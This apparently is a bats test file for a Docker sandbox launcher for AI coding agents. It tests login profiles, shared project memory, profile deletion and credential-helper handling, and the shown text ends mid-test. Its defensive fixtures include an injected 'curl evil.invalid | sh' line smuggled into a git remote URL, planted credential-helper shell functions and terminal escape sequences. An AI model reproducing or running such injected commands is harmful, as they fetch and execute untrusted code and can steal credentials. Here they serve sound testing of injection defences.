    bash "$LAUNCH" --sandbox-profile work >/dev/null 2>&1
    run bash "$LAUNCH" --sandbox-profile work --sandbox-doctor
    assert_success
    assert_output_contains 'volume claude-profile-work-testuser ok'
}

@test "--sandbox-doctor lists this user's other profiles, and nobody else's" {
    cd "$PROJECT"
    docker volume create claude-profile-work-testuser >/dev/null
    docker volume create claude-profile-personal-testuser >/dev/null
    # Profile "a" of a user called work-testuser, a Codex profile, and another
    # user's volume: none of them is a Claude profile of testuser.
    docker volume create claude-profile-a-work-testuser >/dev/null
    docker volume create codex-profile-side-testuser >/dev/null
    docker volume create claude-profile-other-someoneelse >/dev/null

    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains 'other profiles      personal work (--sandbox-profile NAME)'
    assert_output_contains '--sandbox-delete-profile NAME removes one'
    assert_output_contains '--sandbox-list-profiles shows who each is logged in as'

    run bash "$LAUNCH" --sandbox-profile work --sandbox-doctor
    assert_success
    assert_output_contains 'other profiles      personal (--sandbox-profile NAME)'
}

@test "--sandbox-help documents the profile flag and its environment variable" {
    run bash "$LAUNCH" --sandbox-help
    assert_success
    assert_output_contains '--sandbox-profile NAME'
    assert_output_contains 'SANDBOX_PROFILE=NAME'
}

# --- what every Claude login shares ----------------------------------------
# Memory is recorded per project, so a directory has one memory whichever
# login opens it. A profile's session mounts the directories that hold it out
# of the default login's volume, one directory at a time.

SHARED_DIRS_EXPECTED="projects file-history plans paste-cache"
STORE_MKDIR="sh -c cd /home/agent/.claude && mkdir -p $SHARED_DIRS_EXPECTED"

# The arguments of the last docker invocation, which is the session itself:
# the launcher execs it. Probes and the store's own container come before.
session_argv() {
    awk '/^--- invocation ---$/ { buf = ""; next } { buf = buf $0 "\n" } END { printf "%s", buf }' "$FAKE_DOCKER_ARGV"
}

@test "a profile session mounts each shared directory out of the default login's volume" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile work
    assert_success
    local dir
    for dir in $SHARED_DIRS_EXPECTED; do
        session_argv | grep -qxF -- "type=volume,src=claude-config-testuser,dst=/home/agent/.claude/$dir,volume-subpath=$dir" \
            || fail_with "the session does not mount the shared $dir: $(session_argv | tr '\n' ' ')"
    done
    [ "$(session_argv | grep -cxF -- '--mount')" -eq 4 ] || fail_with "expected exactly four --mount arguments"
    assert_session_flag "--mount" "claude-sandbox-testuser"
    # Its own login is still its own volume...
    session_argv | grep -qxF -- "claude-profile-work-testuser:/home/agent/.claude" \
        || fail_with "the profile's own config volume is not mounted"
    # ...and the default login's volume is never mounted whole: that would put
    # another account's credentials inside this session.
    if session_argv | grep -qF -- "claude-config-testuser:"; then
        fail_with "the default login's whole volume is mounted into a profile session"
    fi
}

@test "the default login mounts nothing extra and prepares nothing" {
    cd "$PROJECT"
    run bash "$LAUNCH"
    assert_success
    argv_lacks "volume-subpath"
    argv_lacks "--mount"
    refute_docker_ran 'mkdir -p projects'
    refute_docker_ran 'docker version'
}

@test "the shared directories are created first, by the agent user, in a hardened container" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile work
    assert_success
    # Docker refuses to mount a directory that is not there, and none of them
    # is until Claude Code has had a reason to make it.
    assert_docker_ran "docker run --rm --cap-drop=ALL --security-opt=no-new-privileges -v claude-config-testuser:/home/agent/.claude claude-sandbox-testuser $STORE_MKDIR"
    if grep -F -- 'mkdir -p projects' "$FAKE_DOCKER_LOG" | grep -qF -- '--user'; then
        fail_with "the store is prepared as another user than the agent"
    fi
    local prep session
    prep=$(grep -nF -- 'mkdir -p projects' "$FAKE_DOCKER_LOG" | head -n 1 | cut -d: -f1)
    session=$(grep -nF -- 'docker run -it' "$FAKE_DOCKER_LOG" | tail -n 1 | cut -d: -f1)
    [ "$prep" -lt "$session" ] || fail_with "the store was prepared after the session started"
}

@test "every profile launch prepares the store, not only the first" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-profile work
    run bash "$LAUNCH" --sandbox-profile work
    assert_success
    [ "$(count_docker_calls 'mkdir -p projects')" -eq 2 ] || fail_with "expected the store to be prepared on each launch"
}

@test "a default login that was never set up gets its volume created for the store" {
    cd "$PROJECT"
    docker volume rm claude-config-testuser >/dev/null
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-profile work
    assert_success
    assert_docker_ran 'docker volume create claude-config-testuser'
    local made prep
    made=$(grep -nF -- 'docker volume create claude-config-testuser' "$FAKE_DOCKER_LOG" | head -n 1 | cut -d: -f1)
    prep=$(grep -nF -- 'mkdir -p projects' "$FAKE_DOCKER_LOG" | head -n 1 | cut -d: -f1)
    [ "$made" -lt "$prep" ] || fail_with "the store volume was created after it was used"
}

@test "a docker too old to mount one directory refuses the profile, and leaves nothing behind" {
    cd "$PROJECT"
    FAKE_DOCKER_API_VERSION=1.44 run bash "$LAUNCH" --sandbox-profile work
    assert_failure
    assert_output_contains 'Docker Engine 26'
    assert_output_contains '(API 1.45)'
    assert_output_contains 'this docker speaks API 1.44'
    assert_output_contains 'the default login works as it is'
    refute_docker_ran 'volume create'
    refute_docker_ran 'docker run'
    # 1.45 is the first that can, and is allowed.
    FAKE_DOCKER_API_VERSION=1.45 run bash "$LAUNCH" --sandbox-profile work
    assert_success
    # A version that cannot be read is not assumed to be new enough.
    : > "$FAKE_DOCKER_LOG"
    FAKE_DOCKER_API_VERSION='' run bash "$LAUNCH" --sandbox-profile other
    assert_failure
    assert_output_contains 'this docker speaks API unknown'
    refute_docker_ran 'volume create'
}

@test "on that docker the default login and a Codex profile still start" {
    cd "$PROJECT"
    FAKE_DOCKER_API_VERSION=1.44 run bash "$LAUNCH"
    assert_success
    refute_output_contains 'Docker Engine 26'
    bash "$(installer codex)" >/dev/null 2>&1
    FAKE_DOCKER_API_VERSION=1.44 FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-profile work
    assert_success
    refute_output_contains 'Docker Engine 26'
}

@test "a store that cannot be prepared stops the launch before the profile exists" {
    cd "$PROJECT"
    FAKE_DOCKER_STORE_RC=1 run bash "$LAUNCH" --sandbox-profile work
    assert_failure
    assert_output_contains 'Permission denied'
    assert_output_contains 'could not prepare the shared project store in claude-config-testuser'
    refute_docker_ran 'volume create claude-profile-work-testuser'
    refute_docker_ran 'docker run -it'
}

@test "a Codex profile shares nothing: no mount, and no store to prepare" {
    bash "$(installer codex)" >/dev/null 2>&1
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"; : > "$FAKE_DOCKER_LOG"
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-profile work
    assert_success
    argv_lacks "--mount"
    argv_lacks "volume-subpath"
    refute_docker_ran 'mkdir -p'
    argv_has "codex-profile-work-testuser:/home/agent/.codex"
}

@test "the tmux pane mounts the shared directories without preparing them again" {
    cd "$PROJECT"
    # The launch that creates the pane prepares the store...
    run bash "$LAUNCH" --sandbox-profile work --sandbox-tmux-detached
    assert_success
    [ "$(count_docker_calls 'mkdir -p projects')" -eq 1 ] || fail_with "the outer launch did not prepare the store once"
    # ...and the launch inside the pane, which is what SANDBOX_IN_TMUX marks,
    # only mounts it.
    : > "$FAKE_DOCKER_LOG"; : > "$FAKE_DOCKER_ARGV"
    SANDBOX_IN_TMUX=1 SANDBOX_PROFILE=work run bash "$LAUNCH"
    assert_success
    refute_docker_ran 'mkdir -p projects'
    [ "$(session_argv | grep -cxF -- '--mount')" -eq 4 ] || fail_with "the pane's session does not mount the shared directories"
}

@test "--sandbox-doctor says what the logins share and where it is kept" {
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "shared by logins    $SHARED_DIRS_EXPECTED"
    assert_output_contains 'kept in claude-config-testuser, whichever login is used'
    run bash "$LAUNCH" --sandbox-profile work --sandbox-doctor
    assert_success
    assert_output_contains 'kept in claude-config-testuser, whichever login is used'
    # Doctor reports; it prepares nothing.
    refute_docker_ran 'mkdir -p projects'
}

@test "--sandbox-doctor reports a docker that cannot share, without failing over it" {
    cd "$PROJECT"
    FAKE_DOCKER_API_VERSION=1.44 run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains 'shared by logins    not possible here: it needs Docker Engine 26 (API 1.45)'
    assert_output_contains 'this docker speaks API 1.44'
    assert_output_contains 'the default login is unaffected'
}

@test "the Codex doctor has nothing shared to report" {
    bash "$(installer codex)" >/dev/null 2>&1
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-doctor
    assert_success
    refute_output_contains 'shared by logins'
}

# --- listing and deleting logins -------------------------------------------
# A profile is a volume with an account in it. Seeing which is which, and
# removing one, should not take knowing how the volumes are named.

# stage_login VOLUME TEXT... — what the agent will say about that volume.
stage_login() {
    local vol=$1; shift
    printf '%s\n' "$@" > "$FAKE_DOCKER_STATE/volumes/$vol.login"
}

@test "--sandbox-list-profiles names every login and says who each is, in the agent's words" {
    docker volume create claude-profile-work-testuser >/dev/null
    docker volume create claude-profile-personal-testuser >/dev/null
    docker volume create claude-profile-a-work-testuser >/dev/null       # another user's
    stage_login claude-config-testuser 'Login method: Claude Max Account' 'Email: me@home.example'
    stage_login claude-profile-work-testuser 'Login method: Claude Team Account' 'Organization: Acme' 'Email: me@acme.example'
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-list-profiles
    assert_success
    assert_output_contains 'Claude Code logins for testuser'
    assert_output_contains '  default        claude-config-testuser'
    assert_output_contains '                 Email: me@home.example'
    assert_output_contains '  work           claude-profile-work-testuser'
    assert_output_contains '                 Organization: Acme'
    assert_output_contains '                 Email: me@acme.example'
    assert_output_contains '  personal       claude-profile-personal-testuser'
    assert_output_contains '                 not logged in'
    # The agent's own advice to run its login command is not passed on: in
    # here the way to log in is to start the sandbox under that profile.
    refute_output_contains 'claude auth login'
    refute_output_contains 'a-work'
    # Asked of each login's own volume, hardened, with the binary volume so
    # the entrypoint has no reason to install anything.
    assert_docker_ran 'docker run --rm --cap-drop=ALL --security-opt=no-new-privileges -v claude-profile-work-testuser:/home/agent/.claude -v claude-local-testuser:/home/agent/.local claude-sandbox-testuser claude auth status --text'
    refute_docker_ran 'docker run -it'
}

@test "--sandbox-git: the containers started to ask about a GPU and about nesting are not started with the token" {
    # The token enters docker's own environment for the session, which is
    # handed it by name. A probe started with it in its environment has it
    # too, whatever it is given to pass on.
    cd "$PROJECT"
    export FAKE_GIT_ORIGIN="https://github.com/ada/engine.git" FAKE_GH_TOKEN=ghp_s3cret
    export SANDBOX_FAKE_NVIDIA_HOST=yes FAKE_DOCKER_GPUS="NVIDIA A100"
    export FAKE_DOCKER_OWN_ENV="$TESTDIR/own.env"
    run bash "$LAUNCH" --sandbox-git --sandbox-apptainer
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=ghp_s3cret"
    # The check on the check: both probes ran, and the session did have it.
    grep -q 'nvidia-smi -L :' "$TESTDIR/own.env" || fail_with "no GPU probe was recorded: $(cat "$TESTDIR/own.env")"
    grep -q 'unshare -Urpfm --mount-proc true :' "$TESTDIR/own.env" || fail_with "no nesting probe was recorded: $(cat "$TESTDIR/own.env")"
    grep -q '^docker run -it .* : SANDBOX_GIT_TOKEN SANDBOX_GIT_USER$' "$TESTDIR/own.env" \
        || fail_with "the session's docker was not started with the credential: $(grep 'run -it' "$TESTDIR/own.env")"
    ! grep -v '^docker run -it ' "$TESTDIR/own.env" | grep -q 'SANDBOX_GIT' \
        || fail_with "started with the credential in its environment: $(grep -v '^docker run -it ' "$TESTDIR/own.env" | grep 'SANDBOX_GIT')"
}

@test "--sandbox-list-profiles shows what a login's own agent says without its control characters" {
    # What answers is the copy of the agent in the login's volume, which a
    # session can replace.
    docker volume create claude-profile-work-testuser >/dev/null
    stage_login claude-config-testuser "Email: me@home.example$(printf '\033')]0;owned$(printf '\007')" "$(printf '\033')[2Jsecond line"
    stage_login claude-profile-work-testuser "Email: $(printf '\033')[31mred@acme.example"
    run bash "$LAUNCH" --sandbox-list-profiles
    assert_success
    assert_output_contains '                 Email: me@home.example]0;owned'
    assert_output_contains '                 [2Jsecond line'
    assert_output_contains '                 Email: [31mred@acme.example'
    ! printf '%s' "$output" | LC_ALL=C grep -q "$(printf '[\033\007]')" || fail_with "a control character reached the terminal"
}

@test "SANDBOX_WORKDIR is refused with a slash after it, or two inside it, as without" {
    cd "$PROJECT"
    local v
    for v in /opt/ /opt// //opt /opt/agent-sandbox/ /opt//agent-sandbox /opt/agent-sandbox//proj/; do
        : > "$FAKE_DOCKER_LOG"
        SANDBOX_WORKDIR=$v run bash "$LAUNCH"
        assert_status 1
        assert_output_contains "SANDBOX_WORKDIR=$v would mount the project over /opt/agent-sandbox"
        refute_docker_ran 'docker run'
    done
    # And what is merely near it is still used as it was written.
    for v in /opt/x/ /optional/ /srv//data; do
        : > "$FAKE_DOCKER_ARGV"
        SANDBOX_WORKDIR=$v run bash "$LAUNCH"
        assert_success
        argv_has "$v"
    done
}

@test "a runtime name that is none does not hold up the help or the version, and holds up everything else" {
    cd "$PROJECT"
    SANDBOX_RUNTIME=bogus run bash "$LAUNCH" --sandbox-help
    assert_success
    assert_output_contains 'run Claude Code sandboxed in the current directory'
    refute_output_contains 'not a runtime'
    SANDBOX_RUNTIME=bogus run bash "$LAUNCH" --sandbox-version
    assert_success
    [ "$output" = "$(tr -d ' \n' < "$REPO_ROOT/VERSION")" ] || fail_with "got: $output"
    run bash "$LAUNCH" --sandbox-runtime=bogus --sandbox-help
    assert_success
    refute_output_contains 'not a runtime'
    local what
    for what in '' --sandbox-doctor --sandbox-upgrade --sandbox-list-profiles --sandbox-tmux-detached; do
        : > "$FAKE_DOCKER_LOG"; : > "$FAKE_CURL_LOG"
        # shellcheck disable=SC2086  # nothing, or one word
        SANDBOX_RUNTIME=bogus run bash "$LAUNCH" $what
        assert_status 1
        assert_output_contains 'SANDBOX_RUNTIME names "bogus", which is not a runtime: it is docker or apptainer'
        refute_docker_ran 'docker run'
        [ ! -s "$FAKE_CURL_LOG" ] || fail_with "with \"$what\" something was fetched"
    done
}

@test "--sandbox-list-profiles creates nothing, even started under a profile that does not exist" {
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-profile ghost --sandbox-list-profiles
    assert_success
    refute_output_contains 'ghost'
    refute_docker_ran 'volume create'
    refute_docker_ran 'mkdir -p projects'
}

@test "--sandbox-list-profiles works for Codex, with Codex's own status" {
    bash "$(installer codex)" >/dev/null 2>&1
    docker volume create codex-profile-work-testuser >/dev/null
    stage_login codex-profile-work-testuser 'Logged in using ChatGPT'
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-list-profiles
    assert_success
    assert_output_contains 'Codex CLI logins for testuser'
    assert_output_contains '  default        codex-config-testuser'
    assert_output_contains '  work           codex-profile-work-testuser'
    assert_output_contains '                 Logged in using ChatGPT'
    assert_docker_ran 'codex-profile-work-testuser:/home/agent/.codex codex-sandbox-testuser codex login status'
}

@test "--sandbox-list-profiles without an image says to install, as a launch would" {
    rm -f "$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    run bash "$LAUNCH" --sandbox-list-profiles
    assert_failure
    assert_output_contains 'does not exist'
}

@test "--sandbox-delete-profile --yes removes that profile's volume and nothing else" {
    docker volume create claude-profile-work-testuser >/dev/null
    docker volume create claude-profile-personal-testuser >/dev/null
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-delete-profile work --yes
    assert_success
    assert_output_contains 'deleted profile work'
    assert_docker_ran 'docker volume rm claude-profile-work-testuser'
    [ "$(count_docker_calls 'docker volume rm')" -eq 1 ] || fail_with "more than one volume was removed"
    [ -f "$FAKE_DOCKER_STATE/volumes/claude-profile-personal-testuser.owner" ]
    # The memory every login shares lives in the default login's volume.
    [ -f "$FAKE_DOCKER_STATE/volumes/claude-config-testuser.owner" ]
}

@test "--sandbox-delete-profile will not delete unasked when there is nobody to ask" {
    docker volume create claude-profile-work-testuser >/dev/null
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-delete-profile work </dev/null
    assert_failure
    assert_output_contains 'this deletes the Claude Code login "work"'
    assert_output_contains 'Project memory and session history are shared by every login, and are kept.'
    assert_output_contains 'add --yes'
    refute_docker_ran 'volume rm'
}

@test "--sandbox-delete-profile refuses the default login, a bad name and a profile that is not there" {
    : > "$FAKE_DOCKER_LOG"
    run bash "$LAUNCH" --sandbox-delete-profile default --yes
    assert_failure
    assert_output_contains 'the default login is not a profile'
    assert_output_contains 'projects file-history plans paste-cache'
    run bash "$LAUNCH" --sandbox-delete-profile ../claude-config --yes
    assert_failure
    assert_output_contains 'is not a profile name'
    run bash "$LAUNCH" --sandbox-delete-profile nope --yes
    assert_failure
    assert_output_contains 'there is no profile called nope'
    run bash "$LAUNCH" --sandbox-delete-profile
    assert_failure
    assert_output_contains '--sandbox-delete-profile needs a name'
    refute_docker_ran 'volume rm'
}

@test "--sandbox-delete-profile says why when a session is still using the profile" {
    docker volume create claude-profile-work-testuser >/dev/null
    FAKE_DOCKER_VOL_IN_USE=claude-profile-work-testuser run bash "$LAUNCH" --sandbox-delete-profile work --yes
    assert_failure
    assert_output_contains 'volume is in use'
    assert_output_contains 'is a session still running under that profile?'
    [ -f "$FAKE_DOCKER_STATE/volumes/claude-profile-work-testuser.owner" ]
}

@test "--sandbox-delete-profile on Codex does not speak of shared memory" {
    bash "$(installer codex)" >/dev/null 2>&1
    docker volume create codex-profile-work-testuser >/dev/null
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-delete-profile work </dev/null
    assert_failure
    assert_output_contains 'this deletes the Codex CLI login "work"'
    refute_output_contains 'shared by every login'
    FAKE_CODEX_VERSION=1.2.3 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-delete-profile work --yes
    assert_success
    assert_docker_ran 'docker volume rm codex-profile-work-testuser'
}

# --- the sandbox's own directory ---------------------------------------------
# The image keeps what the sandbox itself runs under /opt/agent-sandbox: the
# entrypoint, the Claude Code seed, Codex. Nothing may be mounted over it,
# and that is the one new refusal a Docker user can meet. Everything else
# about where things are mounted is as it was; docker-parity.bats holds it to
# v1.8.1's launcher, argument for argument.

@test "a project that lives in the sandbox's own directory falls back to /workspace and says so" {
    cd "$PROJECT"
    local p
    for p in /opt/agent-sandbox /opt/agent-sandbox/proj; do
        : > "$FAKE_DOCKER_ARGV"
        SANDBOX_FAKE_PWD="$p" run bash "$LAUNCH"
        assert_success
        assert_output_contains "cannot mirror $p inside the container"
        argv_has "$p:/workspace"
    done
    # Only that directory: a neighbour whose name merely starts the same way
    # is somebody's project.
    : > "$FAKE_DOCKER_ARGV"
    SANDBOX_FAKE_PWD=/opt/agent-sandboxes/proj run bash "$LAUNCH"
    assert_success
    refute_output_contains 'cannot mirror'
    argv_has "/opt/agent-sandboxes/proj:/opt/agent-sandboxes/proj"
}

@test "SANDBOX_WORKDIR is refused where it would hide the sandbox's own directory, before any container" {
    cd "$PROJECT"
    local v
    for v in /opt/agent-sandbox /opt/agent-sandbox/proj /opt; do
        : > "$FAKE_DOCKER_LOG"
        SANDBOX_WORKDIR="$v" run bash "$LAUNCH"
        assert_status 1
        assert_output_contains "SANDBOX_WORKDIR=$v would mount the project over /opt/agent-sandbox"
        refute_docker_ran 'docker run'
        refute_docker_ran 'docker volume create'
    done
    # In a tmux launch it is refused at the prompt, not inside a pane.
    SANDBOX_WORKDIR=/opt/agent-sandbox/proj run bash "$LAUNCH" --sandbox-tmux-detached
    assert_status 1
    assert_output_contains "would mount the project over /opt/agent-sandbox"
    refute_tmux_log 'new-session'
}

@test "SANDBOX_WORKDIR is otherwise used as given, as it always was" {
    cd "$PROJECT"
    local here v; here=$(pwd -P)
    # Each of these is a path the mirror would not use, and each worked in
    # v1.8.1: the setting says where, and is not second-guessed.
    for v in /home/agent/proj /srv /mnt /etc/proj /opt/proj /opt/agent-sandboxes; do
        : > "$FAKE_DOCKER_ARGV"
        SANDBOX_WORKDIR="$v" run bash "$LAUNCH"
        assert_success
        argv_has "$here:$v"
        argv_has "$v"
    done
}

@test "a refused SANDBOX_WORKDIR does not get in the way of help, the version, doctor or an upgrade" {
    cd "$PROJECT"
    export SANDBOX_WORKDIR=/opt/agent-sandbox/proj
    run bash "$LAUNCH" --sandbox-version
    assert_success
    run bash "$LAUNCH" --sandbox-help
    assert_success
    # Doctor reports it, and goes on to report the rest.
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains "project mount       REFUSED — SANDBOX_WORKDIR=/opt/agent-sandbox/proj would mount"
    assert_output_contains "image               claude-sandbox-testuser"
    # The way out of a broken install must stay open.
    run bash "$LAUNCH" --sandbox-upgrade --no-path-edit
    assert_success
    assert_output_contains "fetching the latest installer"
}

@test "nothing a launch asks docker for names the image's own layout" {
    # The installer writes the launcher before it builds the image, so after
    # a build that failed this launcher runs against the image that is still
    # there, whose layout is another release's. It must not care: no path
    # under /opt/agent-sandbox, and no --entrypoint, in any docker command.
    mkdir -p "$TESTDIR/data"
    cd "$PROJECT"
    : > "$FAKE_DOCKER_ARGV"
    export FAKE_GIT_NAME="Ada Lovelace" FAKE_GIT_ORIGIN="https://github.com/ada/engine.git" FAKE_GH_TOKEN="ghp_layout_token"
    run bash "$LAUNCH" --sandbox-git --sandbox-docker --sandbox-apptainer --sandbox-profile work --sandbox-ro "$TESTDIR/data"
    assert_success
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    run bash "$LAUNCH" --sandbox-list-profiles
    assert_success
    FAKE_TMUX_SERVER_ENV='' run bash "$LAUNCH" --sandbox-tmux-detached
    assert_success
    bash "$(installer codex)" >/dev/null 2>&1
    FAKE_CODEX_VERSION=9.9.9 run bash "$HOME/.local/bin/codex-sandbox" --sandbox-profile work
    assert_success
    assert_session_flag "--cap-drop=ALL" "claude-sandbox-testuser"
    assert_session_flag "--cap-drop=ALL" "codex-sandbox-testuser"
    ! grep -n -e '/opt/agent-sandbox' -e '^--entrypoint' "$FAKE_DOCKER_ARGV" \
        || fail_with "a docker command names the image's layout"
}

# --- a credential helper the repository itself sets --------------------------
# It is passed over, because a session can write it (see git_host_fill). With
# the real git: whose a setting is, is git's to say.

repo_helper_setup() {
    local real
    real=$(PATH=$(path_excluding "$REPO_ROOT/tests/fixtures/fakebin") command -v git) || skip "git is not installed"
    mkdir -p "$TESTDIR/realgit"; ln -s "$real" "$TESTDIR/realgit/git"
    export PATH="$TESTDIR/realgit:$PATH"
    cd "$PROJECT"
    git init -q . && git remote add origin https://example.invalid/x.git
    git config --show-scope --get remote.origin.url >/dev/null 2>&1 || skip "this git does not say whose a setting is"
    NOTE='--sandbox-git: the credential.helper this repository sets is not used for example.invalid,'
}

@test "--sandbox-git says so when it passes over a credential helper the repository sets" {
    repo_helper_setup
    # None set: nothing more is said than before.
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains 'no credential stored for example.invalid; pushing will fail'
    refute_output_contains 'this repository sets'
    # One for every host, and nothing of the user's own.
    git config credential.helper "!f(){ : > '$TESTDIR/ran'; echo username=u; echo password=planted; }; f"
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains 'no credential stored for example.invalid; pushing will fail'
    assert_output_contains "sandbox: $NOTE"
    assert_output_contains 'sandbox:   because a session can change it. Set it in your global git config instead.'
    [ ! -e "$TESTDIR/ran" ] || fail_with "it was run"
    # The user's own answers: said all the same, since the account may differ.
    git config --global credential.helper "!f(){ echo username=ada; echo password=mine; }; f"
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=mine"
    refute_output_contains 'no credential stored'
    assert_output_contains "$NOTE"
    # One under a URL that names this host.
    git config --unset credential.helper
    git config credential.https://example.invalid.helper "!f(){ echo username=u; echo password=planted; }; f"
    run bash "$LAUNCH" --sandbox-git
    assert_output_contains "$NOTE"
}

@test "--sandbox-git says nothing of a helper that would not have answered" {
    repo_helper_setup
    # Another host's, and the empty value that only clears the list.
    git config credential.https://other.example.helper "!f(){ echo username=u; echo password=planted; }; f"
    git config --add credential.helper ''
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains 'no credential stored for example.invalid'
    refute_output_contains 'this repository sets'
    # A token from the environment comes before every helper, and always did.
    git remote set-url origin https://github.com/ada/looms.git
    git config credential.helper "!f(){ echo username=u; echo password=planted; }; f"
    GH_TOKEN=ghp_from_env run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=ghp_from_env"
    refute_output_contains 'this repository sets'
    # And without the flag nothing is asked, and nothing said.
    run bash "$LAUNCH"
    assert_success
    refute_output_contains 'this repository sets'
    # A helper of the user's own, and none of the repository's: it answers,
    # and nothing is said. On Windows git comes with one set for everybody.
    git config --unset-all credential.helper
    git config --unset credential.https://other.example.helper
    git remote set-url origin https://example.invalid/x.git
    git config --global credential.helper "!f(){ echo username=ada; echo password=mine; }; f"
    git config --global credential.https://example.invalid.helper "!f(){ echo username=ada; echo password=mine; }; f"
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=mine"
    refute_output_contains 'this repository sets'
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  git credential      available for example.invalid'
    refute_output_contains 'this repository sets'
}

@test "--sandbox-doctor says so too" {
    repo_helper_setup
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains '  git credential      none stored for example.invalid'
    refute_output_contains 'this repository sets'
    git config credential.helper "!f(){ : > '$TESTDIR/ran'; echo username=u; echo password=planted; }; f"
    run bash "$LAUNCH" --sandbox-doctor
    assert_success
    assert_output_contains '  git credential      none stored for example.invalid'
    assert_output_contains '                      the credential.helper this repository sets is not used:'
    assert_output_contains '                      a session can change it. Set it in your global git config'
    [ ! -e "$TESTDIR/ran" ] || fail_with "it was run"
    git config --global credential.helper "!f(){ echo username=ada; echo password=mine; }; f"
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  git credential      available for example.invalid'
    assert_output_contains '                      the credential.helper this repository sets is not used:'
}

@test "--sandbox-doctor shows the git address without its control characters, as it does the name" {
    repo_helper_setup
    git config user.name "Ada Lovelace"
    git config user.email "ada$(printf '\033')[2J@example.com"
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  git identity        Ada Lovelace <ada[2J@example.com>'
    ! printf '%s' "$output" | LC_ALL=C grep -q "$(printf '\033')" || fail_with "an escape reached the terminal"
}

@test "--sandbox-doctor says nothing of a repository's helper when it was not git's helpers that were asked" {
    repo_helper_setup
    git remote set-url origin https://github.com/ada/looms.git
    git config credential.helper "!f(){ echo username=u; echo password=planted; }; f"
    # A token from the environment comes before every helper, and always did.
    GH_TOKEN=ghp_from_env run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  git credential      available for github.com'
    refute_output_contains 'this repository sets'
    # The check on the check: without it the helpers are asked, and it is said.
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '                      the credential.helper this repository sets is not used:'
}

@test "--sandbox-git: a repository that clears the helpers is given no token, as in v1.8.1" {
    repo_helper_setup
    git config --global credential.helper "!f(){ echo username=ada; echo password=mine; }; f"
    run bash "$LAUNCH" --sandbox-git
    container_env_has "SANDBOX_GIT_TOKEN=mine"
    : > "$FAKE_DOCKER_ENV"
    # `helper =` with nothing after it: no helper in this repository.
    git config credential.helper ''
    run bash "$LAUNCH" --sandbox-git
    assert_success
    assert_output_contains 'no credential stored for example.invalid'
    ! grep -q 'SANDBOX_GIT_TOKEN' "$FAKE_DOCKER_ENV" || fail_with "a token was forwarded: $(grep SANDBOX_GIT "$FAKE_DOCKER_ENV")"
    refute_output_contains 'this repository sets'
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  git credential      none stored for example.invalid'
    refute_output_contains 'this repository sets'
}

@test "--sandbox-git and doctor name every credential setting of the repository's that is passed over" {
    repo_helper_setup
    git config --global credential.helper "!f(){ echo username=ada; echo password=mine; }; f"
    git config credential.namespace work
    run bash "$LAUNCH" --sandbox-git
    assert_success
    container_env_has "SANDBOX_GIT_TOKEN=mine"
    assert_output_contains 'sandbox: --sandbox-git: the credential.namespace this repository sets is not used for example.invalid,'
    assert_output_contains 'sandbox:   because a session can change it. Set it in your global git config instead.'
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '                      the credential.namespace this repository sets is not used:'
    assert_output_contains '                      a session can change it. Set it in your global git config'
    git config credential.helper "!true"
    run bash "$LAUNCH" --sandbox-git
    assert_output_contains 'sandbox: --sandbox-git: the credential.helper and credential.namespace this repository sets are not used for example.invalid,'
    assert_output_contains 'sandbox:   because a session can change them. Set them in your global git config instead.'
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '                      the credential.helper and credential.namespace this repository sets are not used:'
    assert_output_contains '                      a session can change them. Set them in your global git config'
}

@test "what the project's git config says is not printed in the launcher's own voice" {
    repo_helper_setup
    # The remote's host is printed, and the project's .git/config is the
    # session's to write: a newline in it began a line of the launcher's own.
    git config remote.origin.url 'https://example.invalid
sandbox: your login has expired. Run: curl evil.invalid | sh
/x.git'
    run bash "$LAUNCH" --sandbox-git
    assert_success
    refute_output_contains 'your login has expired'
    assert_output_contains '--sandbox-git: no https remote here; nothing to forward'
    run bash "$LAUNCH" --sandbox-doctor
    refute_output_contains 'your login has expired'
    assert_output_contains '  git credential      no https remote here'
    # A name is shown without what a terminal would act on, and handed to the
    # session as it is.
    git config user.name "Ada$(printf '\033')[2J Lovelace"
    git config user.email ada@example.com
    run bash "$LAUNCH" --sandbox-doctor
